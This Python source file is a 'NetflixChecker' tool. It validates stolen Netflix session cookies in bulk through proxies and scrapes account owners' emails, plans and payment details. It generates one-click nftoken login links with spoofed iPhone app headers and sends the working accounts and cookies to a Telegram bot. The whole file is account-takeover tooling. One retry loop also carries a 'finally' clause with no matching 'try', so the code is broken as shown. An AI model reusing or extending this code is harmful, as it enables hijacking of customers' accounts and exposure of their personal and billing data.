import copy
import html
import json
import os
import queue
import random
import re
import shutil
import signal
import string
import sys
import threading
import unicodedata
from datetime import datetime, timedelta, timezone

import requests
from urllib3.exceptions import InsecureRequestWarning

# ----------------------------------------------------------------------
# Optional .env loader (no external dependency required)
# ----------------------------------------------------------------------
def load_dotenv_file(path=".env"):
    if not os.path.exists(path):
        return
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for raw in f:
                line = raw.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                key, val = line.split("=", 1)
                key = key.strip()
                val = val.strip().strip('"').strip("'")
                if key and key not in os.environ:
                    os.environ[key] = val
    except Exception:
        pass


load_dotenv_file()

# ----------------------------------------------------------------------
# Telegram Animated Message Effect IDs (private chats only)
# ----------------------------------------------------------------------
TELEGRAM_EFFECT_PRESETS = {
    "fire": "5104841245755520585",       # 🔥
    "party": "5046509151789194507",      # 🎉
    "heart": "5159385139981059251",      # ❤️
    "thumbs_up": "5107584321108051014",  # 👍
    "clap": "5104858069142078462",       # 👏
    "poop": "5044134455711629726",       # 💩
}

# ----------------------------------------------------------------------
# Configuration (env + config.json)
# ----------------------------------------------------------------------
DEFAULT_CONFIG = {
    "txt_fields": {
        "name": True,
        "email": True,
        "max_streams": True,
        "plan_price": True,
        "plan": True,
        "country": True,
        "member_since": True,
        "next_billing": True,
        "extra_members": True,
        "payment_method": True,
        "card": False,
        "phone": False,
        "quality": True,
        "hold_status": True,
        "email_verified": False,
        "membership_status": True,
        "profiles": True,
        "user_guid": False,
    },
    "nftoken": "both",
    "add_emojis": "webhook",
    "notifications": {
        "telegram": {
            "enabled": True,
            "bot_token": "",
            "chat_id": "",
            "mode": "full",
            "plans": "premium",
            "effects_enabled": True,
            "message_effect_id": TELEGRAM_EFFECT_PRESETS["fire"],
            "effects": {
                "premium": TELEGRAM_EFFECT_PRESETS["fire"],
                "standard_with_ads": TELEGRAM_EFFECT_PRESETS["party"],
                "standard": TELEGRAM_EFFECT_PRESETS["thumbs_up"],
                "basic": TELEGRAM_EFFECT_PRESETS["clap"],
                "mobile": TELEGRAM_EFFECT_PRESETS["heart"],
                "default": TELEGRAM_EFFECT_PRESETS["fire"],
            },
        }
    },
    "display": {"mode": "log"},
    "retries": {"error_proxy_attempts": 3, "nftoken_attempts": 1},
    "performance": {
        "request_timeout_seconds": 15,
        "fallback_account_page": False,
        "retry_incomplete_info": False,
        "nftoken_for_free": False,
    },
}
DEFAULT_JSON_CONFIG = json.dumps(DEFAULT_CONFIG, indent=4, ensure_ascii=False)


def merge_config(default_cfg, user_cfg):
    merged = copy.deepcopy(default_cfg)
    if not isinstance(user_cfg, dict):
        return merged
    for key, value in user_cfg.items():
        if key in merged and isinstance(merged[key], dict) and isinstance(value, dict):
            merged[key] = merge_config(merged[key], value)
        else:
            merged[key] = value
    return merged


def load_config():
    config_path = os.getenv("CONFIG_PATH", "config.json").strip() or "config.json"
    cfg = copy.deepcopy(DEFAULT_CONFIG)
    if os.path.exists(config_path):
        try:
            with open(config_path, "r", encoding="utf-8") as f:
                cfg = merge_config(cfg, json.load(f))
        except Exception as e:
            print(f"[WARN] Failed to load {config_path} ({e}); using defaults.")
    else:
        try:
            with open(config_path, "w", encoding="utf-8") as f:
                f.write(DEFAULT_JSON_CONFIG)
        except Exception:
            pass

    tg = cfg.setdefault("notifications", {}).setdefault("telegram", {})
    env_token = os.getenv("TG_BOT_TOKEN", "").strip()
    env_chat = os.getenv("TG_CHAT_ID", "").strip()
    env_effect = os.getenv("TG_MESSAGE_EFFECT_ID", "").strip()
    env_effects_on = os.getenv("TG_EFFECTS_ENABLED", "").strip().lower()
    env_display = os.getenv("DISPLAY_MODE", "").strip().lower()

    if env_token:
        tg["bot_token"] = env_token
    if env_chat:
        tg["chat_id"] = env_chat
    if env_effect:
        tg["message_effect_id"] = TELEGRAM_EFFECT_PRESETS.get(env_effect.lower(), env_effect)
    if env_effects_on in {"true", "1", "yes", "on"}:
        tg["effects_enabled"] = True
    elif env_effects_on in {"false", "0", "no", "off"}:
        tg["effects_enabled"] = False
    if env_display in {"log", "simple"}:
        cfg.setdefault("display", {})["mode"] = env_display

    return cfg, config_path


def resolve_telegram_effect_id(telegram_cfg, plan_key=None):
    if not isinstance(telegram_cfg, dict) or not telegram_cfg.get("effects_enabled", True):
        return None
    chat_id = str(telegram_cfg.get("chat_id") or "").strip()
    # Telegram message_effect_id only applies to private chats (non-negative IDs)
    if chat_id.startswith("-"):
        return None
    effects_map = telegram_cfg.get("effects")
    if isinstance(effects_map, dict) and plan_key:
        mapped = effects_map.get(str(plan_key).strip().lower())
        if mapped:
            mapped_str = str(mapped).strip()
            return TELEGRAM_EFFECT_PRESETS.get(mapped_str.lower(), mapped_str)
    effect_id = telegram_cfg.get("message_effect_id")
    if effect_id is None:
        effect_id = (effects_map or {}).get("default") if isinstance(effects_map, dict) else None
    if not effect_id:
        return None
    effect_str = str(effect_id).strip()
    if effect_str.lower() in {"false", "off", "none", ""}:
        return None
    return TELEGRAM_EFFECT_PRESETS.get(effect_str.lower(), effect_str)


# ----------------------------------------------------------------------
# Constants & paths (Docker/env aware)
# ----------------------------------------------------------------------
APP_VERSION = "6.0.0"
cookies_folder = os.getenv("COOKIES_FOLDER", "cookies")
failed_folder = os.getenv("FAILED_FOLDER", "failed")
broken_folder = os.getenv("BROKEN_FOLDER", "broken")
proxy_file = os.getenv("PROXY_FILE", "proxy.txt")

GLOBAL_STOP_EVENT = threading.Event()

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)


def _signal_handler(signum, _frame):
    print(f"\n[INFO] Signal {signum} received; stopping gracefully...")
    GLOBAL_STOP_EVENT.set()


def is_tty():
    return bool(sys.stdin and sys.stdin.isatty() and sys.stdout and sys.stdout.isatty())


def clear_screen():
    if is_tty():
        os.system("cls" if os.name == "nt" else "clear")


def set_console_title(title):
    if not is_tty():
        return
    if os.name == "nt":
        os.system(f"title NetflixChecker - {title}")
    else:
        sys.stdout.write(f"\033]0;{title}\007")
        sys.stdout.flush()


def color_text(text, code, enabled=True):
    if not enabled or not is_tty():
        return text
    return f"{code}{text}\033[0m"


def create_base_folders():
    for folder in (cookies_folder, failed_folder, broken_folder, "Results"):
        os.makedirs(folder, exist_ok=True)
    if not os.path.exists(proxy_file):
        with open(proxy_file, "w", encoding="utf-8") as f:
            f.write("# ip:port or user:pass@ip:port\n")


def cleanup_stale_temp_files():
    for root in (failed_folder, broken_folder):
        if not os.path.exists(root):
            continue
        for current_root, _, files in os.walk(root):
            for filename in files:
                if filename.lower().endswith(".tmp"):
                    try:
                        os.remove(os.path.join(current_root, filename))
                    except Exception:
                        pass


def _escape_html(text):
    return str(text).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def _decode_unicode_escape(match):
    try:
        return chr(int(match.group(1), 16))
    except Exception:
        return match.group(0)


def decode_netflix_value(value):
    if value is None:
        return None
    cleaned = html.unescape(str(value))
    for src, dst in (("\\x20", " "), ("\\u00A0", " "), ("\\u00a0", " "), ("&nbsp;", " ")):
        cleaned = cleaned.replace(src, dst)
    cleaned = cleaned.replace("\\/", "/").replace('\\"', '"').replace("\\n", " ").replace("\\t", " ")
    for _ in range(3):
        prev = cleaned
        cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", _decode_unicode_escape, cleaned)
        cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", _decode_unicode_escape, cleaned)
        cleaned = cleaned.replace("\\\\", "\\")
        if cleaned == prev:
            break
    return re.sub(r"\s+", " ", cleaned).strip() or None


def sanitize_reason_for_filename(reason):
    cleaned = (decode_netflix_value(reason) or "unknown_reason").strip().lower()
    cleaned = re.sub(r"[^a-z0-9]+", "_", cleaned).strip("_")
    return cleaned or "unknown_reason"


def build_reason_filename(original_name, reason):
    base_name, extension = os.path.splitext(original_name)
    safe_reason = sanitize_reason_for_filename(reason)
    trimmed_base = re.sub(r'[<>:"/\\|?*]+', "_", base_name).strip(" .") or "cookie"
    return f"{safe_reason}_{trimmed_base}{extension or '.txt'}"


def build_bundle_filename(original_name, bundle_index=1, bundle_total=1):
    if bundle_total <= 1:
        return original_name
    base_name, extension = os.path.splitext(original_name)
    safe_base = re.sub(r'[<>:"/\\|?*]+', "_", base_name).strip(" .") or "cookie"
    return f"{safe_base}__part_{bundle_index}_of_{bundle_total}{extension or '.txt'}"


def build_bundle_display_name(original_name, bundle_index=1, bundle_total=1):
    return original_name if bundle_total <= 1 else f"{original_name} [{bundle_index}/{bundle_total}]"


def write_text_file_safely(path, content):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    data = (content if isinstance(content, str) else str(content or "")).encode("utf-8", errors="replace")
    with open(path, "wb") as out_f:
        out_f.write(data)
        out_f.flush()


def move_cookie_with_reason(cookie_path, target_folder, cookie_file, reason):
    if not os.path.exists(cookie_path):
        return
    os.makedirs(target_folder, exist_ok=True)
    target_name = build_reason_filename(cookie_file, reason)
    target_path = os.path.join(target_folder, target_name)
    if os.path.exists(target_path):
        suffix = "".join(random.choices(string.ascii_uppercase + string.digits, k=5))
        base_name, extension = os.path.splitext(target_name)
        target_path = os.path.join(target_folder, f"{base_name}_{suffix}{extension}")
    shutil.move(cookie_path, target_path)


def write_cookie_with_reason(target_folder, cookie_file, reason, content):
    os.makedirs(target_folder, exist_ok=True)
    target_name = build_reason_filename(cookie_file, reason)
    target_path = os.path.join(target_folder, target_name)
    if os.path.exists(target_path):
        suffix = "".join(random.choices(string.ascii_uppercase + string.digits, k=5))
        base_name, extension = os.path.splitext(target_name)
        target_path = os.path.join(target_folder, f"{base_name}_{suffix}{extension}")
    write_text_file_safely(target_path, content)


def load_proxies():
    proxies = []
    if not os.path.exists(proxy_file):
        return proxies
    with open(proxy_file, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            m = re.match(
                r"^(?:(?P<scheme>https?|socks5h?|socks4a?)://)?(?:(?P<user>[^:@\s]+):(?P<pass>[^@\s]+)@)?(?P<host>[^:\s]+):(?P<port>\d+)$",
                s,
                re.I,
            )
            if m:
                scheme = (m.group("scheme") or "http").lower()
                auth = f"{m.group('user')}:{m.group('pass')}@" if m.group("user") else ""
                url = f"{scheme}://{auth}{m.group('host')}:{m.group('port')}"
                proxies.append({"http": url, "https": url})
    return proxies


# ----------------------------------------------------------------------
# Cookie parsing
# ----------------------------------------------------------------------
LOGIN_REQUIRED_NETFLIX_COOKIES = ("NetflixId",)
OPTIONAL_NETFLIX_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_NETFLIX_COOKIE_NAMES = set(LOGIN_REQUIRED_NETFLIX_COOKIES + OPTIONAL_NETFLIX_COOKIES)
CANONICAL_NETFLIX_COOKIE_NAMES = {n.lower(): n for n in ALL_NETFLIX_COOKIE_NAMES}


def canonicalize_netflix_cookie_name(name):
    n = str(name or "").strip()
    return CANONICAL_NETFLIX_COOKIE_NAMES.get(n.lower(), n)


def is_netflix_cookie_entry(domain, name):
    return canonicalize_netflix_cookie_name(name) in ALL_NETFLIX_COOKIE_NAMES or "netflix." in str(domain or "").lower()


def has_required_netflix_cookies(cookie_dict):
    return isinstance(cookie_dict, dict) and bool(decode_netflix_value(cookie_dict.get("NetflixId")))


def split_netscape_cookie_columns(line):
    s = line.strip()
    if not s or (s.startswith("#") and not s.startswith("#HttpOnly_")):
        return []
    if s.startswith("#HttpOnly_"):
        s = s[len("#HttpOnly_"):]
    parts = s.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", s, maxsplit=6)
    return parts if len(parts) >= 7 else []


def extract_netscape_cookie_entries(raw_text):
    entries = []
    for idx, line in enumerate(raw_text.splitlines()):
        parts = split_netscape_cookie_columns(line)
        if len(parts) < 7 or parts[1].upper() not in ("TRUE", "FALSE") or parts[3].upper() not in ("TRUE", "FALSE"):
            continue
        name = canonicalize_netflix_cookie_name(parts[5])
        if not is_netflix_cookie_entry(parts[0], name):
            continue
        entries.append({
            "domain": parts[0].replace("#HttpOnly_", "", 1),
            "tail_match": parts[1].upper(),
            "path": parts[2] or "/",
            "secure": parts[3].upper(),
            "expires": parts[4] or "0",
            "name": name,
            "value": parts[6],
            "position": idx,
        })
    return entries


def extract_json_cookie_entries(content):
    try:
        data = json.loads(content)
    except Exception:
        return []
    if isinstance(data, dict):
        data = data.get("cookies") or data.get("items") or [data]
    if not isinstance(data, list):
        return []
    entries = []
    for idx, c in enumerate(data):
        if not isinstance(c, dict):
            continue
        domain = str(c.get("domain", ""))
        name = canonicalize_netflix_cookie_name(c.get("name", ""))
        if not is_netflix_cookie_entry(domain, name):
            continue
        entries.append({
            "domain": domain,
            "tail_match": "TRUE" if domain.startswith(".") else "FALSE",
            "path": c.get("path", "/"),
            "secure": "TRUE" if c.get("secure") else "FALSE",
            "expires": str(c.get("expirationDate", c.get("expiration", 0))),
            "name": name,
            "value": str(c.get("value", "")),
            "position": idx,
        })
    return entries


def extract_raw_cookie_entries(raw_text):
    pat = re.compile(
        rf"(?:['\"])?(?P<name>{'|'.join(sorted((re.escape(n) for n in ALL_NETFLIX_COOKIE_NAMES), key=len, reverse=True))})(?:['\"])?"
        r"\s*(?:=|:)\s*(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)",
        re.I,
    )
    entries = []
    for idx, m in enumerate(pat.finditer(raw_text)):
        name = canonicalize_netflix_cookie_name(m.group("name"))
        val = m.group("value")
        if len(val) >= 2 and val[0] == val[-1] and val[0] in ("'", '"'):
            val = val[1:-1]
        entries.append({
            "domain": ".netflix.com",
            "tail_match": "TRUE",
            "path": "/",
            "secure": "TRUE" if name == "SecureNetflixId" else "FALSE",
            "expires": "0",
            "name": name,
            "value": val.rstrip(","),
            "position": idx,
        })
    return entries


def cookies_dict_from_netscape(netscape_text):
    out = {}
    for line in netscape_text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7:
            name = canonicalize_netflix_cookie_name(parts[5])
            if is_netflix_cookie_entry(parts[0], name):
                out[name] = parts[6]
    return out


def build_cookie_bundles_from_entries(entries):
    if not entries:
        return []
    by_name = {}
    for e in entries:
        by_name.setdefault(e["name"], []).append(e)
    total = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
    bundles = []
    for i in range(total):
        picked = []
        for vals in by_name.values():
            if i < len(vals):
                picked.append(vals[i])
            elif len(vals) == 1:
                picked.append(vals[0])
        picked.sort(key=lambda x: x["position"])
        netscape_text = "\n".join(
            f"{x['domain']}\t{x['tail_match']}\t{x['path']}\t{x['secure']}\t{x['expires']}\t{x['name']}\t{x['value']}"
            for x in picked
        )
        bundles.append({
            "index": i + 1,
            "total": total,
            "netscape_text": netscape_text,
            "cookies": cookies_dict_from_netscape(netscape_text),
        })
    return bundles


def extract_netflix_cookie_bundles(content):
    for fn in (extract_json_cookie_entries, extract_netscape_cookie_entries, extract_raw_cookie_entries):
        bundles = build_cookie_bundles_from_entries(fn(content))
        if bundles:
            return bundles
    return []


# ----------------------------------------------------------------------
# Account extraction & plan helpers
# ----------------------------------------------------------------------
def extract_first_match(text, patterns, flags=0):
    for p in patterns:
        m = re.search(p, text, flags)
        if m:
            return decode_netflix_value(m.group(1))
    return None


def extract_info(response_text):
    info = {
        "accountOwnerName": extract_first_match(response_text, [r'"accountOwnerName"\s*:\s*"([^"]+)"', r'"firstName"\s*:\s*"([^"]+)"']),
        "email": extract_first_match(response_text, [r'"emailAddress"\s*:\s*"([^"]+)"', r'"email"\s*:\s*"([^"]+)"']),
        "countryOfSignup": extract_first_match(response_text, [r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup"\s*:\s*"([^"]+)"']),
        "memberSince": extract_first_match(response_text, [r'"memberSince"\s*:\s*"([^"]+)"']),
        "nextBillingDate": extract_first_match(response_text, [r'"nextBillingDate"\s*:\s*"([^"]+)"']),
        "userGuid": extract_first_match(response_text, [r'"userGuid"\s*:\s*"([^"]+)"']),
        "membershipStatus": extract_first_match(response_text, [r'"membershipStatus"\s*:\s*"([^"]+)"']),
        "maxStreams": extract_first_match(response_text, [r'"maxStreams"\s*:\s*"?([^",}]+)"?']),
        "localizedPlanName": extract_first_match(response_text, [r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"']),
        "planPrice": extract_first_match(response_text, [r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"planPrice"\s*:\s*"([^"]+)"']),
        "videoQuality": extract_first_match(response_text, [r'"videoQuality"\s*:\s*"([^"]+)"']),
        "holdStatus": extract_first_match(response_text, [r'"holdStatus"\s*:\s*(true|false)'], re.I),
        "paymentMethodType": extract_first_match(response_text, [r'"paymentMethodType"\s*:\s*"([^"]+)"']),
        "maskedCard": extract_first_match(response_text, [r'"maskedCard"\s*:\s*"([^"]+)"']),
    }
    return {k: v for k, v in info.items() if v is not None}


def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    s = unicodedata.normalize("NFKD", str(plan_name))
    s = "".join(c for c in s if not unicodedata.combining(c))
    return re.sub(r"[^\w]+", "_", s.lower()).strip("_") or "unknown"


def is_subscribed_account(info):
    return normalize_plan_key((info or {}).get("membershipStatus")) == "current_member"


def is_on_hold_account(info):
    val = str((info or {}).get("holdStatus") or "").strip().lower()
    return val in {"true", "yes", "1"}


def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value((info or {}).get("localizedPlanName"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    norm = normalize_plan_key(raw_plan)
    if "premium" in norm:
        return "premium", "Premium"
    if "ads" in norm:
        return "standard_with_ads", "Standard With Ads"
    if "standard" in norm:
        return "standard", "Standard"
    if "basic" in norm:
        return "basic", "Basic"
    if "mobile" in norm:
        return "mobile", "Mobile"
    return (norm or "unknown"), (raw_plan or "Unknown")


def get_nftoken_mode(config):
    val = str((config or {}).get("nftoken", "both")).strip().lower()
    return val if val in {"false", "pc", "mobile", "both"} else "both"


def create_nftoken(cookie_dict, attempts=1):
    netflix_id = decode_netflix_value((cookie_dict or {}).get("NetflixId"))
    if not netflix_id:
        return None
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    for _ in range(max(1, int(attempts))):
        try:
            r = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=30, verify=False)
            if r.status_code == 200:
                token = (
                    (((r.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {}
                ).get("token")
                if token:
                    return {"token": token, "expires_at_utc": (datetime.now(timezone.utc) + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")}
        except Exception:
            continue
    return None


def build_telegram_inline_keyboard(nftoken_data, nftoken_mode):
    token = decode_netflix_value((nftoken_data or {}).get("token"))
    if not token or nftoken_mode == "false":
        return None
    buttons = []
    if nftoken_mode in ("both", "mobile"):
        buttons.append({"text": "Phone Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"})
    if nftoken_mode in ("both", "pc"):
        buttons.append({"text": "PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"})
    if nftoken_mode == "both":
        return {"inline_keyboard": [buttons, [{"text": "TV Login", "url": f"https://www.netflix.com/tv8?nftoken={token}"}]]}
    return {"inline_keyboard": [buttons]} if buttons else None


def send_telegram_safe(bot_token, chat_id, message_text, file_name=None, file_content=None, reply_markup=None, message_effect_id=None):
    if not bot_token or not chat_id:
        return

    def _post(effect_id):
        if file_name and file_content is not None:
            url = f"https://api.telegram.org/bot{bot_token}/sendDocument"
            data = {"chat_id": str(chat_id), "caption": message_text, "parse_mode": "HTML"}
            if effect_id:
                data["message_effect_id"] = str(effect_id)
            if reply_markup:
                data["reply_markup"] = json.dumps(reply_markup)
            files = {"document": (file_name, file_content.encode("utf-8", errors="replace"), "text/plain")}
            return requests.post(url, data=data, files=files, timeout=20)
        url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
        payload = {
            "chat_id": str(chat_id),
            "text": message_text,
            "parse_mode": "HTML",
            "disable_web_page_preview": True,
        }
        if effect_id:
            payload["message_effect_id"] = str(effect_id)
        if reply_markup:
            payload["reply_markup"] = json.dumps(reply_markup)
        return requests.post(url, json=payload, timeout=20)

    try:
        resp = _post(message_effect_id)
        # Retry once without message_effect_id if Telegram rejects it (400)
        if resp.status_code == 400 and message_effect_id:
            _post(None)
    except Exception:
        pass


def send_notifications(config, info, is_subscribed, filename, formatted_cookie, raw_cookie_content, nftoken_data=None):
    if not is_subscribed:
        return
    tg = (config.get("notifications") or {}).get("telegram") or {}
    if not tg.get("enabled"):
        return
    plan_key, plan_label = derive_plan_info(info, is_subscribed)
    effect_id = resolve_telegram_effect_id(tg, plan_key)
    email = _escape_html(info.get("email") or "unknown")
    country = _escape_html(info.get("countryOfSignup") or "UNKNOWN")
    msg = (
        f"<b>HIT: {_escape_html(plan_label)}</b>\n"
        f"Email: <code>{email}</code>\n"
        f"Country: <b>{country}</b>"
    )
    keyboard = build_telegram_inline_keyboard(nftoken_data, get_nftoken_mode(config))
    mode = str(tg.get("mode", "full")).lower()
    if mode == "nftoken":
        send_telegram_safe(tg.get("bot_token"), tg.get("chat_id"), msg, reply_markup=keyboard, message_effect_id=effect_id)
    elif mode == "cookie":
        send_telegram_safe(tg.get("bot_token"), tg.get("chat_id"), msg, filename, raw_cookie_content, message_effect_id=effect_id)
    else:
        send_telegram_safe(tg.get("bot_token"), tg.get("chat_id"), msg, filename, formatted_cookie, keyboard, effect_id)


def get_cookie_tasks_from_source(source_path):
    tasks = []
    paths = [source_path] if os.path.isfile(source_path) else [
        os.path.join(source_path, f) for f in os.listdir(source_path) if f.lower().endswith((".txt", ".json"))
    ] if os.path.isdir(source_path) else []

    for path in paths:
        fname = os.path.basename(path)
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                bundles = extract_netflix_cookie_bundles(f.read())
            if not bundles:
                tasks.append({"kind": "missing_cookies", "cookie_file": fname, "cookie_path": path})
                continue
            total = len(bundles)
            for b in bundles:
                tasks.append({
                    "kind": "bundle",
                    "cookie_file": fname,
                    "cookie_path": path,
                    "bundle": b,
                    "bundle_file": build_bundle_filename(fname, b["index"], total),
                    "bundle_label": build_bundle_display_name(fname, b["index"], total),
                    "remove_source_during_result": total <= 1,
                })
        except Exception:
            tasks.append({"kind": "read_error", "cookie_file": fname, "cookie_path": path})
    return tasks


def check_cookies(cookie_source, num_threads=20, config=None):
    config = config or copy.deepcopy(DEFAULT_CONFIG)
    create_base_folders()
    proxies = load_proxies()
    tasks = get_cookie_tasks_from_source(cookie_source)
    if not tasks:
        print("No valid cookie files found.")
        return

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_root = os.path.join("Results", f"Cookies_Method_{ts}")
    os.makedirs(out_root, exist_ok=True)

    counts = {"hits": 0, "free": 0, "bad": 0, "errors": 0}
    total = len(tasks)
    task_queue = queue.Queue(maxsize=max(100, num_threads * 10))
    state_lock = threading.Lock()
    timeout_sec = max(5, int((config.get("performance") or {}).get("request_timeout_seconds", 15)))
    retries = max(1, int((config.get("retries") or {}).get("error_proxy_attempts", 3)))
    nft_retries = max(1, int((config.get("retries") or {}).get("nftoken_attempts", 1)))

    def worker():
        while not GLOBAL_STOP_EVENT.is_set():
            try:
                task = task_queue.get(timeout=0.5)
            except queue.Empty:
                continue
            try:
                kind = task["kind"]
                fname = task["cookie_file"]
                fpath = task["cookie_path"]
                if kind == "read_error":
                    move_cookie_with_reason(fpath, broken_folder, fname, "file_read_error")
                    with state_lock:
                        counts["errors"] += 1
                    continue
                if kind == "missing_cookies":
                    move_cookie_with_reason(fpath, failed_folder, fname, "missing_required_cookies")
                    with state_lock:
                        counts["bad"] += 1
                    continue

                bundle = task["bundle"]
                netscape_text = bundle["netscape_text"]
                cookies = bundle["cookies"]
                if not has_required_netflix_cookies(cookies):
                    write_cookie_with_reason(failed_folder, task["bundle_file"], "missing_required_cookies", netscape_text)
                    with state_lock:
                        counts["bad"] += 1
                    continue

                session = requests.Session()
                session.cookies.update(cookies)
                resp = None
                for _ in range(retries):
                    proxy = random.choice(proxies) if proxies else None
                    try:
                        r = session.get(
                            "https://www.netflix.com/account/membership",
                            headers={"User-Agent": "Mozilla/5.0", "Accept-Encoding": "identity"},
                            proxies=proxy,
                            timeout=timeout_sec,
                        )
                        if r.status_code == 200 and r.text:
                            resp = r
                            break
                    except Exception:
                        continue
                finally:
                    session.close()

                if resp is None:
                    if task["remove_source_during_result"]:
                        move_cookie_with_reason(fpath, broken_folder, fname, "proxy_or_network_error")
                    with state_lock:
                        counts["errors"] += 1
                    continue

                info = extract_info(resp.text)
                if not info.get("countryOfSignup"):
                    if task["remove_source_during_result"]:
                        move_cookie_with_reason(fpath, failed_folder, fname, "incomplete_account_page")
                    with state_lock:
                        counts["bad"] += 1
                    continue

                subscribed = is_subscribed_account(info)
                plan_key, plan_label = derive_plan_info(info, subscribed)
                subfolder = "On Hold" if (subscribed and is_on_hold_account(info)) else (plan_label if subscribed else "Free")
                out_dir = os.path.join(out_root, subfolder)
                os.makedirs(out_dir, exist_ok=True)
                email_safe = re.sub(r'[<>:"/\\|?*]+', "_", info.get("email") or "unknown")
                out_name = f"{info['countryOfSignup']}_{email_safe}.txt"
                nft_data = create_nftoken(cookies, nft_retries) if (subscribed and get_nftoken_mode(config) != "false") else None
                formatted = f"Plan: {plan_label}\nEmail: {info.get('email')}\n\n{netscape_text}\n"
                write_text_file_safely(os.path.join(out_dir, out_name), formatted)
                if task["remove_source_during_result"] and os.path.exists(fpath):
                    os.remove(fpath)
                send_notifications(config, info, subscribed, out_name, formatted, netscape_text, nft_data)
                with state_lock:
                    counts["hits" if subscribed else "free"] += 1
            finally:
                task_queue.task_done()

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(num_threads)]
    for t in threads:
        t.start()

    for task in tasks:
        while not GLOBAL_STOP_EVENT.is_set():
            try:
                task_queue.put(task, timeout=0.5)
                break
            except queue.Full:
                continue

    while not GLOBAL_STOP_EVENT.is_set() and task_queue.unfinished_tasks > 0:
        GLOBAL_STOP_EVENT.wait(0.5)

    GLOBAL_STOP_EVENT.set()
    for t in threads:
        t.join(timeout=2.0)
